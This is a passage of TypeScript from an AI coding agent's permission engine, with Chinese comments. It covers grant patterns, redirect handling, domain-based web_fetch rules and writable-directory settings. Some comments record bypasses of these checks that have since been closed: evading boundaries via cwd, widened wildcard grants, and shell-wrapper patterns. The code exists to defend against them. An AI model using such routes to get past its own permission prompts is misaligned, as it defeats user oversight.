     * 🔴 第 224 项：带重定向的命令，`buildGrantPattern` 记的是**整条命令的精确形态**
     * （见那里的注释），所以这一步天然不会被 `run_command(git log:*)` 这种通配授权命中——
     * 换个写目标就是另一个模式，会重新问一次。这一步因此不用额外守卫。
     */
    const grantPattern = this.buildGrantPattern(toolName, argText);
    if (this.grants.has(grantPattern)) {
      return {
        verdict: Verdict.Allow,
        reason: `你之前对「${grantPattern}」点过一直允许`,
        immune: false,
        forbidAlways: false,
      };
    }

    // ── 8. allow 规则：只剥安全白名单内的变量前缀（第 112 项）──
    const forAllow = stripEnvPrefix(redirect.command, true);
    if (!forAllow.sawHijackVariable) {
      const allowHit = decideByRules(this.rules, toolName, forAllow.command);
      if (allowHit?.action === RuleAction.Allow && redirect.hadRedirect) {
        // 命令本身允许，但往文件里写是重定向新增的副作用，规则没说过——问一次。
        // 「一直允许」照给：它记的是精确形态（见 buildGrantPattern），放不宽。
        return {
          verdict: Verdict.Ask,
          reason: `「${allowHit.rule.toolName}」这条允许规则只说了命令可以跑，没说可以写文件（这次会写：${allWrites.join("、")}）`,
          immune: false,
          forbidAlways: false,
          rulePattern: grantPattern,
        };
      }
      if (allowHit?.action === RuleAction.Allow) {
        return {
          verdict: Verdict.Allow,
          reason: `命中允许规则（来自${allowHit.rule.source}）`,
          immune: false,
          forbidAlways: false,
        };
      }
      if (allowHit?.action === RuleAction.Ask) {
        return {
          verdict: Verdict.Ask,
          reason: `命中询问规则（来自${allowHit.rule.source}）`,
          immune: false,
          forbidAlways: false,
          rulePattern: grantPattern,
        };
      }
    } else {
      log.warn("permission.hijack_var_blocked", { toolName, argText: argText.slice(0, 120) });
    }

    // ── 9. 都没命中 → 问 ──
    return {
      verdict: Verdict.Ask,
      reason: "没有匹配的规则",
      immune: false,
      forbidAlways: false,
      rulePattern: grantPattern,
    };
  }

  /**
   * 「一直允许」记什么模式。
   *
   * 🔴 **第 200 项（2026-07-30 拍板）：就用这个纯规则版，不接小模型。**
   * 取命令的前两个词，够覆盖 `npm run dev` 这类。
   * （第 156 项原来把它列进「小模型只用的四处」，已改判——理由见决策记录第 200 项。
   * 代价是少数命令前缀提得不准，表现为**多问一次**，不是放宽授权。）
   */
  buildGrantPattern(toolName: string, argText: string): string {
    /**
     * 🔴 第 196 项：按参数授权的那一档**记参数本身，不加 `:*`**。
     * 加了的话会记成 `web_fetch(domain:example.com:*)`——
     * 和第 109 项定的规则语法 `web_fetch(domain:example.com)` **不同形**，
     * 用户照着弹窗里那串写进配置文件，会写出一条自己都看不懂的规则。
     */
    if (grantsByExactArgument(toolName)) {
      const exact = argText.trim();
      return exact === "" ? toolName : `${toolName}(${exact})`;
    }

    /**
     * 🔴 **命令里有重定向写时，记**整条命令的精确形态**，不加 `:*`**（第 224 项）。
     *
     * 理由和上面 `web_fetch` 那一档**一模一样**：被授权的对象不只是"跑哪条命令"，
     * 还包括"往哪个文件写"。记成前两个词加通配（`run_command(git log:*)`）的话，
     * 用户点一次「一直允许」，**`git log > 任意文件` 就全放行了**——
     * 而他当时看到的弹窗上只写着一个 `package.json`。实跑复现过。
     *
     * 记成精确形态之后：同一条命令再来照旧免问，换个写目标就是另一个模式、
     * 会重新问一次。**「一直允许」仍然有用，只是不再顺手放宽授权范围。**
     */
    if (stripRedirects(argText).hadRedirect) {
      const exact = argText.trim();
      return exact === "" ? toolName : `${toolName}(${exact})`;
    }

    /**
     * ⚠️ **这里看起来能记出 `run_command(bash:*)` 这种吓人的模式，但它放不出去。**
     * 2026-07-30 穷举 23 种外壳调用形态实测过（第 199 项，查实后撤销）：
     * 每一种要么被 `segmentCommand` **剥开**（于是这里拿到的是内层命令，
     * 压根轮不到外壳名），要么被标 `opaque` ——而 **opaque 一律不许走 allow**。
     * 两种情况互补，**没有第三种**。真正兜住它的是那条 opaque 性质，
     * 已由 `permission.test.ts` 的「opaque 绝不放行」一组测试锁死，**别把它拆了**。
     */
    const words = argText.trim().split(/\s+/).slice(0, 2).join(" ");
    return words === "" ? toolName : `${toolName}(${words}:*)`;
  }

  grantAlways(pattern: string): void {
    this.grants.add(pattern);
  }

  /** 把判定结果转成给界面的弹窗请求（第 1.1 项那两个一问一答口子之一）。 */
  toRequest(
    toolName: string,
    displayName: string,
    argText: string,
    result: PermissionDecisionResult,
  ): PermissionRequest {
    return {
      toolName,
      summary: `${displayName}：${argText.slice(0, 300)}`,
      ...(result.rulePattern === undefined ? {} : { rulePattern: result.rulePattern }),
      immune: result.immune,
      // 🔴 这两样是类型化字段，不再塞进无类型的 `detail`——
      // 那条路上任何一处对不上都会悄悄退成 `forbidAlways: false`，
      // 而那意味着给危险命令显示「一直允许」。见 `PermissionRequest` 的注释。
      forbidAlways: result.forbidAlways,
      reason: result.reason,
    };
  }
}

/**
 * 从工具调用里抠出权限判定要的两样：**用来匹配规则的文本**、**这次会写哪些路径**。
 *
 * 各工具的参数形状不同，这里是唯一知道「哪个字段是路径、哪个是命令」的地方。
 * 新增工具时如果它会写文件，记得在这里登记——否则第 135 项那道
 * 「写到工作区外面要问」的闸对它不生效。
 */
export function describeCallForPermission(call: {
  toolName: string;
  argumentsJson: string;
}): { argText: string; writePaths: string[]; cwd?: string; detail?: Record<string, unknown> } {
  let args: Record<string, unknown>;
  try {
    args = JSON.parse(call.argumentsJson) as Record<string, unknown>;
  } catch {
    // 参数拼坏了：交给工具层去报错，权限这边按最保守的处理——
    // 用原始串当匹配文本，命中不了任何 allow 规则，于是降级成要问。
    return { argText: call.argumentsJson, writePaths: [] };
  }

  const str = (key: string): string | undefined =>
    typeof args[key] === "string" ? (args[key] as string) : undefined;

  /**
   * 弹窗要给用户看的是「这次真的会做什么」，而不只是一句摘要。
   * 详情走 PermissionRequest.detail（UiPort 一直有这个字段，但此前没有生产者）；
   * 大文本只截前 4000 个字符，并明确标出截断，避免把几十万字塞进一次 SSE。
   */
  const detailLimit = 4000;
  const clip = (value: unknown): { text: string; length: number; truncated: boolean } => {
    const text = typeof value === "string" ? value : "";
    return { text: text.slice(0, detailLimit), length: text.length, truncated: text.length > detailLimit };
  };

  switch (call.toolName) {
    /**
     * 🔴 第 218 项：`cwd` 必须跟着交出去。
     *
     * 它曾经在这里被丢掉，而命令里的相对路径全靠它才知道指向哪——
     * 于是把路径挪进 `cwd` 就能同时躲开免疫层和第 135 项的可写边界。
     * 详见 `decideOne` 里 `base` 那段。
     */
    case "run_command":
    case "powershell": {
      const cwd = str("cwd");
      const command = clip(str("command") ?? "");
      return {
        argText: str("command") ?? "",
        writePaths: [],
        ...(cwd === undefined || cwd === "" ? {} : { cwd }),
        detail: {
          kind: "command",
          command: command.text,
          commandLength: command.length,
          commandTruncated: command.truncated,
          ...(cwd === undefined || cwd === "" ? {} : { cwd }),
        },
      };
    }
    case "edit_file": {
      const path = str("path") ?? "";
      const oldText = clip(str("old_text") ?? "");
      const newText = clip(str("new_text") ?? "");
      return {
        argText: path,
        writePaths: path === "" ? [] : [path],
        detail: {
          kind: "edit_file",
          path,
          oldText: oldText.text,
          oldTextLength: oldText.length,
          oldTextTruncated: oldText.truncated,
          newText: newText.text,
          newTextLength: newText.length,
          newTextTruncated: newText.truncated,
          replaceAll: args["replace_all"] === true,
        },
      };
    }
    case "write_file": {
      const path = str("path") ?? "";
      const content = clip(str("content") ?? "");
      return {
        argText: path,
        writePaths: path === "" ? [] : [path],
        detail: {
          kind: "write_file",
          path,
          content: content.text,
          contentLength: content.length,
          contentTruncated: content.truncated,
        },
      };
    }
    case "read_file":
    case "glob_files":
    case "search_code":
      return { argText: str("path") ?? str("pattern") ?? "", writePaths: [] };
    /**
     * 🔴 第 109 项：网页抓取按**域名**授权，规则形如 `web_fetch(domain:example.com)`。
     *
     * **原来 `web_fetch` 连这个 switch 都没进**，掉进 default 分支——
     * 匹配文本是整串 JSON（`{"url":"https://…","prompt":"…"}`），
     * 于是 `domain:example.com` 这条规则**永远匹配不上**，静默失效。
     *
     * 修法是**把工具入参换算成规则内容**（`domain:${new URL(url).hostname}`），
     * 再走普通的精确匹配——不给匹配器加特例分支。
     * 好处是「一直允许」记下来的模式（`buildGrantPattern`）**天然就是**
     * `web_fetch(domain:example.com)`，和规则语法同形。
     *
     * ⚠️ **不做子域名通配**：`domain:example.com` 不匹配 `api.example.com`。
     * 拿的就是 `hostname` 全等——域名是安全边界，"看着像同一家"不等于同一家。
     */
    case "web_fetch": {
      const url = str("url") ?? "";
      const detail = { kind: "web_fetch", url };
      try {
        return { argText: `domain:${new URL(url).hostname}`, writePaths: [], detail };
      } catch {
        // 网址都解析不了：原样当匹配文本。它匹配不到任何 domain 规则，
        // 于是落到「问用户」那一档——比猜一个域名安全。
        return { argText: url, writePaths: [], detail };
      }
    }
    default: {
      // 认不出的工具：把参数原样拼出来当匹配文本，路径按保守处理（不声明写）。
      // 这样它匹配不到宽泛的 allow 规则，会走到「问用户」那一档。
      return { argText: call.argumentsJson.slice(0, 300), writePaths: [] };
    }
  }
}

/** 第 135 项：`permissions.additionalDirectories` 解析结果。 */
export interface AdditionalDirectories {
  /** 校验通过、已解析成绝对路径的目录。 */
  dirs: string[];
  /**
   * 🔴 被跳过的（带原因）。**调用方必须把它打到用户看得见的地方**——
   * 这是可写边界，"我以为声明了其实没生效"和"边界被悄悄撑开"一样危险。
   */
  skipped: Array<{ raw: string; why: string }>;
}

/**
 * 第 135 项：从配置里读「扩展可写目录」。
 *
 * 字段名和嵌套位置沿用这类配置的通行写法：`permissions.additionalDirectories`。
 *
 * 🔴 **这个字段只认用户级配置**——裁剪在 `config/settings.ts` 那边做。
 * 第 59 项那道门防的就是「clone 一个仓库，它的配置就把你的行为（含权限）改掉」，
 * 而这一项改的正是**可写边界本身**：撑开之后 `engine.ts` 那句
 * 「要写到工作区外面 → 问」就不再触发，`acceptEdits` 模式下等于静默放行。
 *
 * 两类问题分开处理，判据是**"谁的错"**：
 *   · **配置写错了**（不是数组、元素不是字符串、给了相对路径）→ **抛错**。
 *     这是人写错的，改一下就好，不该带着一个半生效的可写边界启动。
 *   · **环境变了**（目录不在了、是个文件、没权限读）→ **跳过并说出来**。
 *     EACCES/EPERM 这类尤其不该让启动崩：
 *     不该因为某个声明过的目录被删了就起不来。但**跳过必须出现在输出里**，不许只进日志。
 */
export function parseAdditionalDirectories(
  settings: Record<string, unknown> | undefined,
  source: string,
): AdditionalDirectories {
  const raw = settings?.["additionalDirectories"];
  if (raw === undefined) return { dirs: [], skipped: [] };
  if (!Array.isArray(raw)) {
    throw new TideError(
      ErrorKind.Configuration,
      `${source}里的 permissions.additionalDirectories 必须是一个字符串数组`,
      { guidance: `写成 "additionalDirectories": ["C:/Users/你/Desktop"] 这样。` },
    );
  }

  const dirs: string[] = [];
  const skipped: Array<{ raw: string; why: string }> = [];

  for (const entry of raw) {
    if (typeof entry !== "string" || entry.trim() === "") {
      throw new TideError(
        ErrorKind.Configuration,
        `${source}里的 permissions.additionalDirectories 有一项不是非空字符串：${JSON.stringify(entry)}`,
      );
    }
    // `~` 展开。只认开头那个，路径中间的 ~ 是普通字符。
    const expanded =
      entry === "~" || entry.startsWith("~/") || entry.startsWith("~\\")
        ? join(homedir(), entry.slice(1))
        : entry;

    /**
     * 🔴 **必须是绝对路径**，这是我们的作用域逼出来的。
     *
     * 一次性的命令行参数（跟着 cwd 走）按 cwd 解析相对路径还说得通，
     * 而我们这个字段**只能来自用户级全局配置**，
     * 相对路径在那里意味着**每个项目解析到不同的目录**——
     * 对一条"可写边界"声明来说那是陷阱，不是便利。
     */
    if (!isAbsolute(expanded)) {
      throw new TideError(
        ErrorKind.Configuration,
        `${source}里的 permissions.additionalDirectories 只收绝对路径，这一项是相对的：${entry}`,
        {
          guidance:
            "这是全局配置，相对路径在每个项目下都指向不同地方。写绝对路径，或者用 ~/ 开头。",
        },
      );
    }

    const abs = resolve(expanded);
    let stats;
    try {
      stats = statSync(abs);
    } catch (err) {
      // ENOENT / EACCES / EPERM 都归到这里：环境的问题，不该拦住启动。
      skipped.push({ raw: entry, why: `读不到这个目录（${(err as NodeJS.ErrnoException).code ?? "未知"}）` });
      continue;
    }
    if (!stats.isDirectory()) {
      skipped.push({ raw: entry, why: "这是个文件，不是目录" });
      continue;
    }
    dirs.push(abs);
  }

  return { dirs, skipped };
}

export function parseRulesFromSettings(
  settings: Record<string, unknown> | undefined,
  source: string,
): PermissionRule[] {
  if (!settings) return [];
  const out: PermissionRule[] = [];
  const sections: Array<[string, RuleAction]> = [
    ["deny", RuleAction.Deny],
    ["ask", RuleAction.Ask],
    ["allow", RuleAction.Allow],
  ];
  for (const [key, action] of sections) {
    const list = settings[key];
    if (!Array.isArray(list)) continue;
    for (const raw of list) {
      if (typeof raw !== "string") continue;
      out.push(parseRule(raw, action, source));
    }
  }
  return out;
}
